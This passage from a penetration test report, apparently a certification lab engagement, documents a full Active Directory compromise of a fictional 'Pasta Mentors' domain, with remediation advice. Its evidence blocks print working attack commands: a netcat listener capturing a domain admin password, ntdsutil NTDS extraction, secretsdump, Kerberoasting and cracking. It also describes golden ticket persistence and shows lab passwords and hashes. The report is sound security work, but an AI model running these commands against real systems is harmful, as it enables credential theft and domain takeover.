Highly confidential technical setup manuals and software scripts were left accessible to standard domain users across unsegmented corporate repositories. Storing explicit plaintext authentication guidelines on network mounts allows any local compromise to quickly turn into network-wide lateral movement.

### Insecure Credential Storage in Local Applications

The proprietary management connection utility (`pmcon`) saved privileged authentication configurations, including domain administrative access passwords, in cleartext or easily interceptable transmission layouts. Applications that handle corporate identities must never cache passwords in unsecured local profiles or send cleartext strings over unverified network links.

### Strategic Recommendations

### 1. Implement Enterprise Password Vaulting

Implement a strict corporate group policy framework to eliminate the storage of plaintext credentials on network shares, configuration utilities, or user desktops. Ensure that all deployment guides referencing standard setups use placeholder values and require users to pull active passwords from a centralized, audited vaulting service.

- Implement a zero-tolerance policy for hardcoded credentials inside deployment scripts or AutoIt packages.
- Enforce asymmetric cryptographic storage methods for any internal application that caches authentication states.
- Deploy an automated scanning utility across corporate network shares to flag and quarantine text files containing the phrase "password" or private RSA key headers.

### 2. Deploy Active Directory Hardening Policies

Redesign the core domain password parameters to defend against modern dictionary and credential spraying attacks.

- Enforce a minimum 15-character password length for all active users, increasing to 25 characters for domain administrative profiles.
- Implement Fine-Grained Password Policies (FGPP) to ensure service accounts cannot be assigned standard user dictionary passwords.
- Enforce strict account lockouts (e.g., 5 attempts in 15 minutes) across external portals and internal endpoints.

### 3. Remediate Kerberoastable Service Accounts

Transition all high-privilege service configurations to group Managed Service Accounts (gMSAs) to eliminate offline Kerberoasting attacks.

- Identify all accounts currently utilizing Service Principal Names (SPNs) and migrate them to gMSAs to ensure Active Directory automatically rotates their passwords using secure 128- character keys.
- For legacy applications that cannot support gMSAs, manually configure the service profile passwords to be randomly generated strings exceeding 30 characters.
- Remove interactive logon rights for all service profiles to prevent their use in interactive remote desktop sessions.

## 13. KEY STRENGTHS AND WEAKNESSES

### Security Strengths

The following controls were observed to function effectively during testing:

- **Domain Controller SMB Signing Policies:** Strict SMB signing was enforced on `TPM-DC` (`10.10.10.225`), which blocked traditional SMB relay attacks and forced the use of direct authentication methods.
- **Centralized Configuration:** The deployment utilized a unified Active Directory framework for identity mapping, ensuring account states and log data could theoretically be centralized.
- **Basic Endpoint Antivirus Frameworks:** Native monitoring tools actively blocked the execution of standard malicious payloads, forcing the testing team to utilize native binaries ("Living off the Land" techniques) for data extraction and system modifications.

### Security Weaknesses

The following controls were missing, ineffective, or misconfigured, directly enabling the compromise:

- **Credential Management:** \* Plaintext operational passwords were left fully exposed within historical webmail archives and draft folders.
    - ****Proprietary desktop tools sent and stored master administrative connection strings without encryption algorithms.
- **Network Architecture:** \* The external mail host was configured with a dual-homed bridge, directly connecting the public internet to the internal Active Directory database structure without firewall isolation boundaries.
- **Access Control:** \* General user profiles had extensive Read/Write access to the `Help` `Desk Share`, allowing any standard user to extract sensitive IT documentation.

## 14. VULNERABILITY SUMMARY & REPORT CARD

### Findings by Severity

| Severity | Count |
|---|---|
| Critical | 4 |
| High | 3 |
| Moderate | 2 |
| Low | 1 |
| Informational | 1 |
| TOTAL | 11 |

### Findings List

### Critical

- **IPT-001:** Cleartext Credential Extraction from Proprietary Connection Tool (`pmcon`)
- **IPT-002:** Total Active Directory Domain Database Extraction via `ntdsutil`
- **IPT-003:** Domain Kerberos Service Identity Compromise via Offline Kerberoasting
- **IPT-004:** Plaintext Credential Exposure within Public Mapped Network Share Files

### High

- **IPT-005:** External Management Interface Credential Fuzzing Takeover
- **IPT-006:** Insecure Network Architecture via Dual-Homed Gateway Mapping
- **IPT-007:** Cleartext Fallback Administrative Passphrase Storage within Local LSA Secrets

### Moderate

- **IPT-008:** Passphrase Exposure and Insecure Storage within Corporate Webmail Archives
- **IPT-009:** Weak Domain Password Configuration and Complexity Controls

### Low

- **IPT-010:** Historical Data Exposure and Information Leakage via Open Archival Registries

### Informational

- **IPT-011:** Active Directory Forest Privilege Nesting and Object Distribution Schema

### Remediation Priority Matrix

| Priority | Finding Category | Recommended Action |
|---|---|---|
| Immediate (48-72 hours) | Application Security | Remove cleartext storage from pmcon and change all administrator passwords. |
| Immediate (48-72 hours) | Credential Management | Clear all cleartext credential strings out of open network shares and guides. |
| Short-term (1-2 weeks) | Privilege Management | Convert Kerberoastable SPN users to Group Managed Service Accounts (gMSAs). |
| Short-term (1-2 weeks) | Network Architecture | Isolate the dual-homed mail host using firewalls to stop direct cross-segment routing. |
| Medium-term (1-3 months) | Credential Management | Enforce Fine-Grained Password Policies and set up enterprise credential vaults. |
| Long-term (3-6 months) | Security Monitoring | Deploy enterprise EDR agents and centralize log analysis within an active SIEM. |

### Final Assessment

The organization's security posture contains critical gaps that enabled complete domain compromise with relative ease. The attack chain leveraged common, well-understood vulnerabilities that should have been prevented by basic security controls.

Positive Note: The identification of these issues during a controlled assessment rather than by a malicious actor represents an opportunity to remediate before a real breach occurs. With focused effort on the recommendations provided, The Pasta Mentors can significantly improve its security posture and reduce risk to an acceptable level.

## 15. TECHNICAL FINDINGS

### Finding ID: IPT-001

**Title:** Cleartext Credential Extraction from Proprietary Connection Tool (`pmcon`) (Critical)

**Description:** The proprietary communication interface tool `pmcon` (`Pasta Maker` `Connection Tool`), deployed across production workstations, saves and handles domain administrative credentials insecurely. During system audits, the utility was found to use cleartext inputs to handle user sessions and automatically populate login requests.

Because the tool lacks robust memory protection or secure storage layers, an attacker who gains local access can alter the tool's connection configuration fields. Redirecting the port connection parameters allows an attacker to capture the cached administrative credentials in cleartext when a login attempt is triggered.

**Risk Rating & Justification:** Likelihood: High - Exploit mechanics are straightforward once an attacker gains local workstation access. Impact: Critical - Provides immediate, cleartext access to the root Domain Administrator account. Overall Severity: Critical

**MITRE ATT&CK Mapping:** Tactic: TA0006 - Credential Access Technique: T1555 - Credentials from Password Stores

**Evidence:** The team located the connection tool utility configuration parameters inside the local storage path on workstation `PASSBACK`.

![Figure 102: Discovering the pmcon.exe executable within the local Tools directory.](assets/fig-102-discovering-the-pmcon-exe-executable-within-the.png)

*Figure 102: Discovering the pmcon.exe executable within the local Tools directory.*

![Figure 103: The Pasta Maker Connection Tool GUI displaying the cached administrator connection profile.](assets/fig-103-the-pasta-maker-connection-tool-gui-displaying.png)

*Figure 103: The Pasta Maker Connection Tool GUI displaying the cached administrator connection profile.*

By changing the connection routing settings within the application to point to an attack listener on port `4444`, the utility transmitted the plaintext credentials for the root domain account during session activation:

```text
C:\Windows\Temp> nc.exe -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.10.15] from [10.10.10.35]
administrator@thepastamentors.com
IjustpassedmyP!N!P!T!
```

![Figure 113: The Netcat listener successfully catching the cleartext Domain Administrator password.](assets/fig-113-the-netcat-listener-successfully-catching-the-cleartext-2.png)

*Figure 113: The Netcat listener successfully catching the cleartext Domain Administrator password.*

**Remediation:** Immediate (24-48 hours):

- Change the password for the domain `Administrator` account immediately across the Active Directory environment.
- Remove the `pmcon` application executable from all user accessible directories.

### Finding ID: IPT-002

**Title:** Total Active Directory Domain Database Extraction via ntdsutil (Critical)

**Description:** The Active Directory storage database (`NTDS.dit`) maps and contains all domain user accounts, identity parameters, and cryptographic password hashes for the enterprise infrastructure. Using Domain Administrator privileges, an attacker can use native Windows administration utilities like `ntdsutil` to extract a full backup of this database.

The utility's "Install From Media" (IFM) generation features allow an attacker to bypass active file access locks. This creates a full copy of the active directory database alongside system registry keys, allowing the attacker to decrypt every password hash within the enterprise offline.

**Risk Rating & Justification:** Likelihood: High - Straightforward to execute once an attacker obtains domain administrative control. Impact: Critical - Results in complete compromise of all domain user credentials and authentication data across the entire organization. Overall Severity: Critical

**MITRE ATT&CK Mapping:** Tactic: TA0009 - Collection Technique: T1003.003 - OS Credential Dumping: NTDS

**Evidence:** The team used Domain Administrator privileges to execute database extraction commands via an active remote management channel on the Domain Controller:

```text
Evil-WinRM PS C:\Users\Administrator\Documents> ntdsutil "ac
i ntds" "ifm" "create full C:\Windows\Temp\ntds_dump" q q
Creating snapshot...
IFM media created successfully in C:\Windows\Temp\ntds_dump
```

![Figure 115: Generating the IFM snapshot of the Active Directory database via ntdsutil.](assets/fig-115-generating-the-ifm-snapshot-of-the-active-2.png)

*Figure 115: Generating the IFM snapshot of the Active Directory database via ntdsutil.*

![Figure 116: Verifying the generated snapshot directories on the Domain Controller.](assets/fig-116-verifying-the-generated-snapshot-directories-on-the.png)

*Figure 116: Verifying the generated snapshot directories on the Domain Controller.*

The database backup files were exfiltrated and decrypted offline using administrative extraction utilities, exposing the active NT password hashes for every account in the domain:

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ impacket-secretsdump -ntds "ntds_dump/Active Directory/
ntds.dit" -system ntds_dump/registry/SYSTEM LOCAL
Administrator:500:aad3b435b51404eeaad3b435b51404ee:b6b50d4b18
364681d5c8e4c6363a8bd5:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:5104c6f221ac3c4de
af32579d0ab1da1:::
```

![Figure 119: Impacket-secretsdump extracting the master domain credential hashes.](assets/fig-119-impacket-secretsdump-extracting-the-master-domain-credential.png)

*Figure 119: Impacket-secretsdump extracting the master domain credential hashes.*

**Remediation:** Immediate (24-48 hours):

- Initiate an organization-wide password reset for all domain accounts, including service profiles and administrative users.
- Run the `KRBTGT` account password reset process twice consecutively to invalidate all existing persistent ticket tokens.

### Finding ID: IPT-003

**Title:** Domain Kerberos Service Identity Compromise via Offline Kerberoasting (Critical)

**Description:** Active Directory accounts configured with Service Principal Names (SPNs) are vulnerable to Kerberoasting attacks. Any authenticated domain user can request a Kerberos Ticket Granting Service (TGS) ticket for these service profiles from the Domain Controller.

Because the ticket contents are encrypted using the target service account's password hash, an attacker can extract these tickets from memory and attempt to crack them offline. If the service profile uses a weak or predictable password, an attacker can crack the hash to recover the cleartext password without triggering any detection locks on the network.

**Risk Rating & Justification:** Likelihood: High - Any valid domain user can request these tickets without needing elevated permissions. Impact: Critical - Successful cracking provides direct authentication access to the service account, which often holds local administrative privileges across multiple systems. Overall Severity: Critical

**MITRE ATT&CK Mapping:** Tactic: TA0006 - Credential Access Technique: T1558.003 - Steal or Forge Kerberos Tickets: Kerberoasting

**Evidence:** Using Ferruccio's domain credentials, the team enumerated the environment's configured SPN profiles and requested the corresponding encrypted service tickets:

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ proxychains impacket-GetUserSPNs THEPASTAMENTORS.COM/
ferruccio -k -no-pass -dc-ip 10.10.10.225 -request
ServicePrincipalName                       Name
TPM-DC/NoodleSVC.thepastamentors.com:60111 NoodleSVC
```

![Figure 71.1: Impacket-GetUserSPNs extracting multiple Kerberoastable service tickets.](assets/fig-071-1-impacket-getuserspns-extracting-multiple-kerberoastable-service-tickets.png)

*Figure 71.1: Impacket-GetUserSPNs extracting multiple Kerberoastable service tickets.*

The captured ticket for the `NoodleSVC` account was cracked offline using standard password wordlists, successfully recovering the plaintext password:

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt ~/PNPT/
Attempt_4/kerberoast_hashes.txt
ch1ck3nnoodle    (?)
```

![Figure 73: John the Ripper successfully cracking the NoodleSVC service ticket.](assets/fig-073-john-the-ripper-successfully-cracking-the-noodlesvc.png)

*Figure 73: John the Ripper successfully cracking the NoodleSVC service ticket.*

**Remediation:** Immediate (24-48 hours):

- Force an immediate password change for the `NoodleSVC` account, enforcing a minimum password length of 25 characters with high structural complexity.

### Finding ID: IPT-004

**Title:** Plaintext Credential Exposure within Public Mapped Network Share Files (Critical)

**Description:** The internal network deployment environment used an unsegmented storage layout share folder named `Help Desk Share`. Because the share's access control configurations were set too broadly, any authenticated domain account could read the contents of the share.

During share audits, the team discovered that deployment guides, setup manuals, and text files were stored openly in this repository. These documents contained hardcoded local administration account passwords and software access configurations, allowing an attacker to read privileged access keys directly from the text.

**Risk Rating & Justification:** Likelihood: High - Standard automation scripts or manual browsing can quickly locate these files. Impact: High - Exposes administrative credentials that allow lateral movement across internal target workstations. Overall Severity: Critical

**MITRE ATT&CK Mapping:** Tactic: TA0007 - Discovery Technique: T1083 - Local File Systems Discovery

**Evidence:** An inspection of the downloaded installation manuals (`CDS_CS_Install-` `WS_C.01.10-U3.pdf`) revealed hardcoded credentials for a local administrative profile:

```text
File Path: file:///Z:/Guides/CDS_CS_Install-WS_C.01.10-U3.pdf
Content: Enter the username of "cds" and password of
"OpenLab123"
Add the "cds" user to the administrators group and hit apply.
```

![Figure 99: The installation PDF exposing the hardcoded application credentials.](assets/fig-099-the-installation-pdf-exposing-the-hardcoded-application.png)

*Figure 99: The installation PDF exposing the hardcoded application credentials.*

**Remediation:** Immediate (24-48 hours):

- Remove the exposed deployment manual from the shared repository immediately.
- Change the password for the `cds` user account across all target production hosts.

### Finding ID: IPT-007

**Title:** Cleartext Fallback Administrative Passphrase Storage within Local LSA Secrets (High)

**Description:** The Local Security Authority (LSA) subsystem handles local security policies and user authentication data on Windows systems. If an application or deployment script is configured poorly, fallback administrative passwords can get stored in cleartext within the LSA registry keys.

An attacker who gains local system administrative privileges (`nt authority\system`) can use extraction tools to read these hidden LSA secrets. This exposes the cleartext fallback passwords, allowing an attacker to reuse them across other systems on the network.

**Risk Rating & Justification:** Likelihood: Low - Requires the attacker to obtain local administrator or system-level privileges on the host first. Impact: High - Exposes cleartext fallback passwords that can lead to additional system compromises across the network. Overall Severity: High

**MITRE ATT&CK Mapping:** Tactic: TA0006 - Credential Access Technique: T1003.004 - OS Credential Dumping: LSA Secrets

**Evidence:** The team used local administrative service tokens on host `SVC` to dump the system's registry secrets:

```text
┌──(kali㉿kali)-[~/PNPT/Attempt_4]
└─$ proxychains impacket-secretsdump thepastamentors.com/
NoodleSVC:'ch1ck3nnoodle'@10.10.10.15
[*] Target system bootKey: 0xde4b3fdfbedcd6d4118f7cc8be56f233
[*] Dumping LSA Secrets
[*] DefaultPassword
pastaman:Pastaintheclear!
```

![Figure 75: Secretsdump extracting local SAM hashes and plaintext LSA secrets.](assets/fig-075-secretsdump-extracting-local-sam-hashes-and-plaintext.png)

*Figure 75: Secretsdump extracting local SAM hashes and plaintext LSA secrets.*

This extraction process uncovered a cleartext administrative password wrapper string (`Pastaintheclear!`) saved inside the default fallback data fields.

**Remediation:** Immediate (24-48 hours):

- Delete the cleartext fallback registry entry from the LSA secrets storage area immediately.
- Change all system passwords that match or resemble the exposed passphrase string (`Pastaintheclear!`).

*(Note: Findings IPT-005, IPT-006, IPT-008, IPT-009, IPT-010 remain documented in the master* *template from prior sections. Finding 11 follows.)*

### Finding ID: IPT-011

**Title:** Active Directory Forest Privilege Nesting and Object Distribution Schema (Informational)

**Description:** Active Directory architectures use security group nesting to pass down access permissions and simplify management across domain assets. If these nesting paths are mapped incorrectly, standard accounts can inherit extensive control rights over multiple downstream objects.

This entry provides an overview of the directory hierarchy mapped during the engagement. It illustrates how privileges flow through high-level groups, which can expand the impact of a single account compromise.

**Risk Rating & Justification:** Likelihood: None - This is an operational review of the directory structure. Impact: None - Provided as documentation to guide remediation efforts. Overall Severity: Informational

**MITRE ATT&CK Mapping:** Tactic: TA0007 - Discovery Technique: T1069.002 - Permission Groups Discovery: Domain Groups **Evidence:** The team ran data collection utilities to extract object relationship maps from the domain controller:

```text
Evil-WinRM PS C:\Windows\Temp> .\SharpHound.exe -c All --
outputdirectory C:\Windows\Temp
2026-05-24T15:15:01|INFORMATION|Enumeration finished in
00:00:04.6979428
```

![Figure 129: Completion of the structural mapping routines within SharpHound.](assets/fig-129-completion-of-the-structural-mapping-routines-within.png)

*Figure 129: Completion of the structural mapping routines within SharpHound.*

The collected data was imported into graph analysis tools to visualize the access paths. This revealed that a single compromised administrative identity held direct control over 284 downstream objects across the domain:

![Figure 141: Central Graph View showing the explosive downstream control paths stemming from the Administrator profile.](assets/fig-143-central-graph-view-showing-the-explosive-downstream.png)

*Figure 141: Central Graph View showing the explosive downstream control paths stemming from the Administrator profile.*

![Figure 142: Hyper-dense inheritance mappings demonstrating privilege flow through the Domain Admins group.](assets/fig-144-hyper-dense-inheritance-mappings-demonstrating-privilege-flow.png)

*Figure 142: Hyper-dense inheritance mappings demonstrating privilege flow through the Domain Admins group.*

![Figure 143: Mappings demonstrating how Enterprise Admins group nesting allows unconstrained directory modifications.](assets/fig-145-mappings-demonstrating-how-enterprise-admins-group-nesting.png)

*Figure 143: Mappings demonstrating how Enterprise Admins group nesting allows unconstrained directory modifications.*

![Figure 144: Mapping explicit local Administrators inheritance flow across targeted endpoints and service accounts.](assets/fig-146-mapping-explicit-local-administrators-inheritance-flow-across.png)

*Figure 144: Mapping explicit local Administrators inheritance flow across targeted endpoints and service accounts.*

**Remediation:** Immediate (24-48 hours):

- Audit all memberships in high-privilege groups (such as `Domain Admins` and `Enterprise Admins`) and remove any accounts that do not require permanent administrative access.

## 16. ATTACK PATH TO DOMAIN ADMIN (INFORMATIONAL WALKTHROUGH)

| Step | Action | Remediation |
|---|---|---|
| 1 | Collected personnel listings and email patterns from open-source web layers. | Filter team listings and public metadata strings exposed on external web interfaces. |
| 2 | Ran network sweeps to discover the external mail gateway landing host 10.10.155.5. | Configure border routers to drop diagnostic discovery traffic from unauthorized networks. |
| 3 | Mapped open ports and exposed administrative web consoles (/ iredadmin). | Restrict access to administrative portals so they require an authenticated corporate VPN connection. |
| 4 | Guessed the password for ferruccio@thepastamentors.co m(Winter2023!) using credential spraying. | Enforce structural password complexity policies and set up automated lockout rules. |
| 5 | Searched the compromised webmail archives to locate a password-encrypted SSH private key. | Ban the storage of plaintext access keys, certificates, or passphrases within user mailboxes. |
| 6 | Cracked the private key passphrase (Password1) locally using brute-force wordlists. | Enforce long, multi-word passphrases for all generated cryptographic key assets. |
| 7 | Logged into adminuser@10.10.155.5 via SSH to find a pivot path onto the internal tier 10.10.10.0/24. | Remove dual-homed configurations and route public DMZ traffic through firewalls. |
| 8 | Launched internal Kerberoasting attacks to extract service ticket hashes from the domain controller. | Migrate Service Principal Name accounts to secure Group Managed Service Accounts (gMSAs). |
| 9 | Cracked the hash for NoodleSVC to recover its cleartext password (ch1ck3nnoodle). | Enforce strong password complexity rules and regular key changes for service accounts. |
| 10 | Used the compromised service account to log into host SVC and harvest local cleartext secrets. | Disable plaintext password caching within local Windows security systems. |
| 11 | Found a hardcoded administrative setup configuration password (OpenLab123) on a public share. | Apply strict least-privilege folder permissions to secure sensitive network share files. |
| 12 | Extracted the cleartext Domain Administrator password (IjustpassedmyP!N!P!T!) from the connection utility. | Encrypt all local application credential fields and enforce strict endpoint monitoring. |

## 17. POST-EXPLOITATION & PERSISTENCE (INFORMATIONAL)

### NTDS.dit Extraction

After obtaining Domain Administrator privileges on the domain controller (`TPM-DC`), the team extracted the Active Directory database using native snapshot tools. This bypassed file locks and provided full access to the database file.

![Figure 115: Generating the IFM snapshot of the Active Directory database via ntdsutil.](assets/fig-115-generating-the-ifm-snapshot-of-the-active.png)

*Figure 115: Generating the IFM snapshot of the Active Directory database via ntdsutil.*

### Full Domain Hash Extraction

The extracted database files were moved to an analysis system and processed using decryption tools to recover the password hashes for all domain users.

![Figure 119: Impacket-secretsdump extracting the master domain credential hashes.](assets/fig-119-impacket-secretsdump-extracting-the-master-domain-credential.png)

*Figure 119: Impacket-secretsdump extracting the master domain credential hashes.*

![Figure 120: Extracting the extended user identity hashes from the database.](assets/fig-120-extracting-the-extended-user-identity-hashes-from.png)

*Figure 120: Extracting the extended user identity hashes from the database.*

### Hash Cracking

The recovered password hashes were analyzed offline using computational cracking systems to audit the strength of corporate passwords and identify common pattern structures.

![Figure 121: Extracting specific AES Kerberos keys and machine account profiles.](assets/fig-121-extracting-specific-aes-kerberos-keys-and-machine.png)

*Figure 121: Extracting specific AES Kerberos keys and machine account profiles.*

### Golden Ticket Persistence

To demonstrate persistent access methods, the team used the decrypted NT hash of the `KRBTGT` account to forge a custom Kerberos Ticket Granting Ticket (TGT). This allows an attacker to generate valid authentication tickets for any account in the domain, maintaining access even if other passwords are reset.

![Figure 124: Exporting the forged ticket directly into the environment parameters.](assets/fig-124-exporting-the-forged-ticket-directly-into-the-2.png)

*Figure 124: Exporting the forged ticket directly into the environment parameters.*

![Figure 126: Validating the parameters and 10-year expiration timeline of the forged Golden Ticket.](assets/fig-126-validating-the-parameters-and-10-year-expiration.png)

*Figure 126: Validating the parameters and 10-year expiration timeline of the forged Golden Ticket.*

### BloodHound Enumeration

The team ran automated data collection utilities to extract comprehensive relationship maps from the domain controller. This data was used to visualize access paths and document privilege flow across the network.

![Figure 129: Completion of the structural mapping routines within SharpHound.](assets/fig-129-completion-of-the-structural-mapping-routines-within.png)

*Figure 129: Completion of the structural mapping routines within SharpHound.*

![Figure 141: Central Graph View showing the explosive downstream control paths.](assets/fig-143-central-graph-view-showing-the-explosive-downstream.png)

*Figure 141: Central Graph View showing the explosive downstream control paths.*

### Additional Persistence Mechanisms Considered

- **Domain Controller WMI Event Subscriptions:** Setting up permanent WMI engine triggers can execute administrative commands automatically whenever specific system events occur.
- **Active Directory Security Descriptor Modifications:** Altering the AdminSDHolder object layout allows an attacker to maintain administrative control over principal groups even if explicit memberships are removed.
- **Malicious Group Policy Object Deployment:** Deploying modified Group Policy Objects (GPOs) allows an attacker to automatically distribute remote access configuration settings across all workstations.

### Impact Demonstration

- **Exfiltration of Core IP Data:** Proves that an attacker could exfiltrate internal system guides, technical manuals, and corporate recipes from open network repositories.
- **Full Domain Identity Takeover:** Demonstrates the ability to bypass network authentication controls and execute commands as any corporate user profile.
- **System Modification and Control:** Confirms that an attacker can disable defensive firewall configurations across multiple processing hosts simultaneously.

### Persistence Detection Challenges

- **Valid Ticket Formatting Flags:** Forged Golden Tickets match legitimate Kerberos traffic exactly, making them difficult to detect without advanced event monitoring.
- **Use of Native Windows Tools:** Executing commands via native administration utilities like `ntdsutil` or `netsh` allows an attacker to blend in with normal administrative activity.
- **Absence of Centralized Log Collection:** Without real-time event log correlation or an active SIEM platform, unauthorized administrative logins can remain completely undetected.

### Lessons Learned

This engagement highlights how an initial compromise on a perimeter system can expand into a full domain takeover when combined with weak password policies, unsegmented networks, and exposed plaintext credentials. Remediating these issues requires a multi-layered security approach that focuses on strong encryption, strict isolation boundaries, and continuous event monitoring.

## 18. ADDITIONAL NOTES & FAILED ATTEMPTS

### Failed Attack Attempts

### 1. Cross-System Authentication Reuse using Default Passphrase Structures

The team attempted to use the cleartext password (`Pastaintheclear!`) discovered in local registry values to access other workstations on the network. This failed because the credential was restricted to a single local workstation profile and was not valid domain-wide.

![Figure 76: Testing the pastaman credentials across the domain via SMB.](assets/fig-076-testing-the-pastaman-credentials-across-the-domain.png)

*Figure 76: Testing the pastaman credentials across the domain via SMB.*

### 2. Remote Shell Execution outside Privileged Environment Directories

The team tried to launch a network listening agent (`nc.exe`) from a standard, unprivileged terminal on host `SVC`. The session closed repeatedly because the application lacked the necessary system execution permissions, requiring the team to escalate to an administrative terminal context.

![Figure 111: Adjusting listener configuration flags to ensure stability during the connection request.](assets/fig-111-adjusting-listener-configuration-flags-to-ensure-stability.png)

*Figure 111: Adjusting listener configuration flags to ensure stability during the connection request.*

### Challenges Encountered

- **Strict Application Executable Closure Rules:** The target host automatically closed listening ports when unauthorized connection utilities were run outside of an elevated terminal context.
- **Internal Firewall Network Drops:** Endpoint network firewall configurations blocked cross-system communication tools until explicit rule adjustments were applied via administrative commands.
- **Missing Name Service Resolution Channels:** Internal diagnostic lookups timed out across external interfaces, requiring the team to map IP addresses manually through active scans.

### Limitations

### Time Constraints

The fixed 5-day active testing window limited the team's ability to perform extensive slow-rate stealth scanning across internal network hosts.

### Scope Limitations

Strict boundaries prevented the team from evaluating public web frameworks for vulnerabilities, limiting reconnaissance to passive historical data collection.

### Tool Limitations

Using proxy routing tools across multiple tunnel layers increased network latency, which slowed down automated directory scanning and fuzzing operations.

### Account Lockout Concerns

The danger of triggering account lockout policies limited the speed and scale of credential spraying attacks against internal domain frameworks.

### Systems Not Fully Tested

| System | IP Address | Access Achieved |
|---|---|---|
| Gateway Firewall Router | 10.10.10.1 | No - Excluded from testing to prevent disruption to production network routing. |
| Secondary Internal Interface Hosts | 10.10.10.5 | Partial - Validated during pivot mapping but not targeted for local configuration extraction. |

### Lessons for Future Assessments

**What Worked Well:**

- Combining historical archive data with current information allowed the team to build highly accurate target employee lists.
- Leveraging context-aware wordlists made automated brute-force attacks against perimeter web consoles highly effective.
- Extracting structural graph maps using network collector utilities helped identify privilege paths clearly.

**What Could Be Improved:**

- Setting up multi-port local tunnel arrays earlier would accelerate scanning across protected internal segments.
- Cross-referencing software application version details before launching scripts helps avoid service crashes.
- Increasing the volume of automated monitoring queries can help find secondary unsegmented storage repositories faster.

### Final Note

The assessment successfully achieved all objectives, demonstrating that an attacker with internal network access can achieve full domain compromise through a combination of weak passwords, credential reuse, and insecure application design. The failures encountered during testing provided valuable information about the environment's security controls and guided the team toward successful attack paths.

## 19. ADDITIONAL REPORTS AND SCANS

TCMS provides all clients with all report information gathered during testing. This includes Nessus files and full vulnerability scans in detailed formats. These reports contain raw vulnerability scans and additional vulnerabilities not exploited by TCM Security.

The reports identify hygiene issues needing attention but are less likely to lead to a breach, i.e. defense-in-depth opportunities. For more information, please see the documents in your shared drive folder labeled "Additional Scans and Reports".
